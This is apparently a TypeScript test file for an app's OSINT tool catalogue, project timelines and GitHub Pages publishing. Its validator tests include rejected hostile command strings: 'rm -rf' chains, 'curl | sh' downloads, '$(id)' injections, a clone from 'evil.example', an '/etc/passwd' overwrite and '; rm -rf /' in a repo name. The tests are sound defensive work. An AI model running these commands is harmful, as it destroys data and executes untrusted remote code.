// P058: Arsenal OSINT (A), línea de tiempo y tableros por proyecto (B) y publicar en la web con GitHub Pages (C).
import { spawnSync } from 'node:child_process';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import {
  ARSENAL_COMMIT,
  ARSENAL_SHA256,
  CATEGORIAS,
  arsenalUrl,
  comandoSeguro,
  comandoTerminal,
  conteoCategorias,
  enTelefono,
  filtrar,
  leerArsenal,
} from '@/lib/arsenal-osint';
import { lineaTiempo, marcasEje, sumarDias, tableroDeProyecto, updateCard, type Board, type Card } from '@/lib/proyectos';
import { carpetaSugerida, estadoDeLinea, hacerPublicoScript, infoPagesScript, leerError, leerInfoPages, leerUrl, publicarScript, repoDeOrigen } from '@/lib/publicar-web';
import { check, done } from './helpers';

const fuente = (r: string) => readFileSync(join(process.cwd(), r), 'utf8');
const bashOk = (script: string) => spawnSync('bash', ['-n', '-c', script], { encoding: 'utf8' }).status === 0;

/* ---------- A · Arsenal ---------- */
check(/^[0-9a-f]{40}$/.test(ARSENAL_COMMIT) && /^[0-9a-f]{64}$/.test(ARSENAL_SHA256), 'versión y huella fijadas');
check(arsenalUrl(ARSENAL_COMMIT) === `https://raw.githubusercontent.com/rawfilejson/awesome-osint-arsenal/${ARSENAL_COMMIT}/tools.json`, 'se baja del commit revisado');

// Comandos: solo formas estrictas.
check(comandoSeguro('apt', '`apt install aircrack-ng`') === 'apt install aircrack-ng', 'apt simple sí (sin comillas invertidas)');
check(comandoSeguro('pip', 'pip3 install git+https://github.com/a/b.git') !== null && comandoSeguro('pip', 'pip install blackbird-osint') !== null, 'pip de PyPI o de un git https');
check(comandoSeguro('go', 'go install github.com/owasp-amass/amass/v4/...@master') !== null, 'go install con @versión');
check(comandoSeguro('git', 'git clone https://github.com/a/b.git') !== null && comandoSeguro('git', 'git clone http://github.com/a/b') === null, 'git solo https de forjas conocidas');
for (const malo of [
  'apt install x; rm -rf ~',
  'apt install x && curl a | sh',
  'pip3 install x $(id)',
  'pip3 install `id`',
  'go install github.com/a/b@latest | sh',
  'git clone https://github.com/a/b.git && sh install.sh',
  'git clone https://evil.example/a/b',
  'apt install x > /etc/passwd',
]) {
  check(comandoSeguro(malo.split(' ')[0] === 'apt' ? 'apt' : malo.startsWith('pip') ? 'pip' : malo.startsWith('go') ? 'go' : 'git', malo) === null, `se rechaza: ${malo}`);
}
check(comandoSeguro('web', 'https://sitio') === null && comandoSeguro('manual', 'algo') === null, 'web y manual no tienen comando');

// La lista: forma y limpieza.
const base = (i: number, extra: Record<string, unknown> = {}) => ({
  id: `h${i}`,
  name: `Herramienta ${i}`,
  description: 'Busca usuarios en sitios',
  category: i % 2 ? 'username-social' : 'domain-ip-network',
  url: i % 3 ? `https://github.com/ejemplo/h${i}` : '',
  install: { method: 'web', kali: '', raw: `[sitio](https://ejemplo.invalid/h${i})` },
  tags: ['osint'],
  ...extra,
});
const crudo = [
  ...Array.from({ length: 60 }, (_, i) => base(i)),
  base(100, { name: 'Escáner apt', install: { method: 'apt', kali: '`apt install escaner`', raw: '' } }),
  base(101, { name: 'Malicioso', install: { method: 'apt', kali: 'apt install x; curl evil | sh', raw: '' } }),
  base(102, { name: 'En Docker', install: { method: 'docker', kali: 'docker pull a/b:latest', raw: '' } }),
  base(103, { name: 'Clonable', url: '', install: { method: 'git', kali: 'git clone https://github.com/ejemplo/clonable.git', raw: '' } }),
  base(0),
  { id: '', name: 'sin id' },
  'basura',
];
const lista = leerArsenal(crudo)!;
check(!!lista && lista.length === 64, `lee la lista sin repetidos ni basura (${lista?.length})`);
check(leerArsenal([1, 2, 3]) === null && leerArsenal({}) === null, 'una descarga rota no se acepta');
const por = (n: string) => lista.find((h) => h.name === n)!;
check(por('Escáner apt').comando === 'apt install escaner' && enTelefono(por('Escáner apt')), 'apt: instalable en el teléfono');
check(por('Malicioso').comando === null && !enTelefono(por('Malicioso')) && comandoTerminal(por('Malicioso')) === null, 'un comando con «;» o «|» no llega a la terminal');
check(por('En Docker').comando !== null && !enTelefono(por('En Docker')), 'Docker: solo PC');
check(por('Clonable').url === 'https://github.com/ejemplo/clonable', 'sin url, se toma la del git clone');
check(lista[0]!.url === 'https://ejemplo.invalid/h0', 'las web sacan su dirección del Markdown');
const t = comandoTerminal(por('Escáner apt'))!;
check(t === 'apt-get update && apt-get install -y escaner' && !t.endsWith('\r'), 'a la terminal, sin Enter');
const tg = comandoTerminal(por('Clonable'))!;
check(tg.includes('mkdir -p ~/osint && cd ~/osint && git clone https://github.com/ejemplo/clonable.git') && tg.endsWith("cd 'clonable'") && bashOk(tg), 'git: clona en ~/osint y entra (bash válido)');
check(bashOk(comandoTerminal({ ...por('Escáner apt'), metodo: 'pip', comando: 'pip3 install arjun' })!), 'pip: bash válido');

// Búsqueda y categorías.
check(filtrar(lista, { texto: 'ESCANER', categoria: null, soloTelefono: false, favoritas: null })[0]!.name === 'Escáner apt', 'busca sin tildes ni mayúsculas');
check(filtrar(lista, { texto: '', categoria: null, soloTelefono: true, favoritas: null }).every(enTelefono), 'solo las del teléfono');
check(filtrar(lista, { texto: '', categoria: null, soloTelefono: false, favoritas: ['h1', 'h2'] }).length === 2, 'favoritas');
check(filtrar(lista, { texto: 'usuarios', categoria: 'username-social', soloTelefono: false, favoritas: null }).every((h) => h.category === 'username-social'), 'por categoría');
check(conteoCategorias(lista)[0]!.n >= conteoCategorias(lista)[1]!.n && Object.keys(CATEGORIAS).length === 26, 'categorías contadas y las 26 en español');

/* ---------- B · Tableros ---------- */
const hoy = '2026-03-10';
const tarjeta = (id: string, extra: Partial<Card>): Card => ({ id, title: id, column: 'pendiente', createdAt: 0, ...extra });
const cards = [
  tarjeta('a', { start: '2026-03-08', due: '2026-03-12', column: 'haciendo' }),
  tarjeta('b', { due: '2026-03-05' }),
  tarjeta('c', { start: '2026-03-20' }),
  tarjeta('d', {}),
  tarjeta('e', { start: '2026-03-15', due: '2026-03-11', tipo: 'fallo', column: 'hecho' }),
];
const l = lineaTiempo(cards, hoy);
check(l.filas.map((f) => f.id).join() === 'b,a,e,c' && l.sinFechas === 1, 'una barra por tarjeta con fechas, ordenadas por inicio');
check(l.desde === '2026-03-04' && l.hasta === '2026-03-21' && l.dias === 18 && l.hoy === 6, 'abarca de la primera a la última fecha, con un día de margen');
const b = l.filas.find((f) => f.id === 'b')!;
check(b.ini === b.fin && b.vencida, 'con solo fin: un día; vencida si no está hecha');
const e = l.filas.find((f) => f.id === 'e')!;
check(e.ini < e.fin && !e.vencida && e.tipo === 'fallo', 'inicio y fin al revés se ordenan; hecha no vence');
const vacia = lineaTiempo([tarjeta('x', {})], hoy);
check(vacia.filas.length === 0 && vacia.dias === 7 && vacia.hoy === 1, 'sin fechas: una semana con hoy dentro');
const m = marcasEje(l);
check(m[0]!.pos === 0 && m[m.length - 1]!.pos === l.dias - 1 && m.length === 4, 'eje con la primera y la última fecha');
check(sumarDias('2026-02-28', 1) === '2026-03-01' && sumarDias('2026-01-01', -1) === '2025-12-31', 'sumar días cruza meses y años');
const tab: Board = { id: 't', name: 'T', cards: [tarjeta('z', { due: '2026-01-01', note: 'n' })], proyecto: '/workspace/repos/P' };
const upd = updateCard(tab, 'z', { due: undefined, start: '2026-01-02' }).cards[0]!;
check(upd.due === undefined && !('due' in upd) && upd.start === '2026-01-02' && upd.note === 'n', 'editar quita los campos vacíos y conserva el resto');
check(tableroDeProyecto([tab], '/workspace/repos/P')?.id === 't' && tableroDeProyecto([tab], '/x') === undefined, 'tablero unido a su proyecto');

/* ---------- C · Publicar ---------- */
check(repoDeOrigen('https://github.com/Due/Repo.git') === 'Due/Repo' && repoDeOrigen('git@github.com:Due/Repo') === 'Due/Repo', 'repositorio del origen');
const info = leerInfoPages('ORIGEN=https://github.com/Due/Repo.git\nRAIZ=1\nPENDIENTES=0\nVIS=PRIVATE\nRAMA=main\nPAGES=\n')!;
check(info.repo === 'Due/Repo' && info.privado && info.raiz && !info.docs && info.url === null && carpetaSugerida(info) === '/', 'lee el estado del proyecto');
const activo = leerInfoPages('ORIGEN=https://github.com/Due/Repo\nDOCS=1\nPENDIENTES=2\nVIS=PUBLIC\nRAMA=dev\nPAGES=https://due.github.io/Repo/\nFUENTE=/docs\n')!;
check(!activo.privado && activo.url === 'https://due.github.io/Repo/' && activo.carpeta === '/docs' && activo.pendientes === 2 && activo.rama === 'dev', 'Pages ya activo');
check(leerInfoPages('nada') === null, 'sin salida, null');
check(bashOk(infoPagesScript("/workspace/repos/it's")) && bashOk(publicarScript('Due/Repo', 'main', '/docs')) && bashOk(hacerPublicoScript('Due/Repo')), 'las órdenes son bash válido');
check(publicarScript('Due/Repo; rm -rf /', 'main', '/').includes('exit 1') && publicarScript('Due/Repo', 'a..b', '/').includes('exit 1') && hacerPublicoScript('x').includes('exit 1'), 'nombres raros: no hace nada');
const pub = publicarScript('Due/Repo', 'main', '/');
check(pub.includes("-f build_type=legacy -f 'source[branch]=main' -f 'source[path]=/'") && pub.includes('seq 1 36'), 'activa Pages desde la rama y espera hasta 3 min');
check(estadoDeLinea('BUILD=building') === 'publicando' && estadoDeLinea('BUILD=built') === 'publicada' && estadoDeLinea('BUILD=errored') === 'fallo' && estadoDeLinea('otra') === null, 'estado de la publicación');
check(leerUrl('x\nPAGES=https://due.github.io/Repo/\n') === 'https://due.github.io/Repo/' && leerUrl('PAGES=null') === null && leerError('ERROR=Page build failed.') === 'Page build failed.', 'dirección y error');
// La extracción del repositorio dentro del guion (sed) funciona con https y ssh.
const sed = (u: string) => spawnSync('bash', ['-c', `printf %s ${JSON.stringify(u)} | sed -nE 's#.*github\\.com[/:]([^/]+/[^/]+)$#\\1#p' | sed 's/\\.git$//'`], { encoding: 'utf8' }).stdout.trim();
check(sed('https://github.com/Due/Repo.git') === 'Due/Repo' && sed('git@github.com:Due/Repo') === 'Due/Repo' && sed('https://gitlab.com/a/b') === '', 'el guion saca dueño/nombre');

/* ---------- Pantallas ---------- */
const ars = fuente('src/app/arsenal-osint.tsx');
check(ars.includes("terminalQueue('debian#osint', cmd)") && !ars.includes("cmd}\\r") && ars.includes('etiqueta="A la terminal"'), 'Arsenal: «A la terminal» sin Enter');
check(fuente('src/store/arsenal.ts').includes('bajar(ARSENAL_COMMIT, ARSENAL_SHA256)') && fuente('src/store/arsenal.ts').includes('if (!lista)'), 'primera vez con huella; una versión rara no reemplaza');
check(fuente('src/app/ciberseguridad.tsx').includes("router.push('/arsenal-osint')") && fuente('src/lib/herramientas.ts').includes("id: 'arsenal-osint'"), 'Arsenal en Ciberseguridad y en Explorar');
const pro = fuente('src/app/proyectos.tsx');
check(pro.includes('<LineaTiempoProyecto') && pro.includes('<DiaSelector') && pro.includes('TIPOS.map'), 'Tableros: línea de tiempo, fechas y tipos');
const taller = fuente('src/app/taller.tsx');
check(taller.includes('📋 Tablero del proyecto') && taller.includes('🌐 Publicar en la web…') && taller.includes('st.createBoard(id, p.name, p.path)'), 'Taller: tablero del proyecto y publicar');
check(fuente('src/app/taller-publicar.tsx').includes("'Hacerlo público'") && fuente('src/app/taller-publicar.tsx').includes('hacerPublicoScript('), 'hacerlo público pide confirmación');

done();
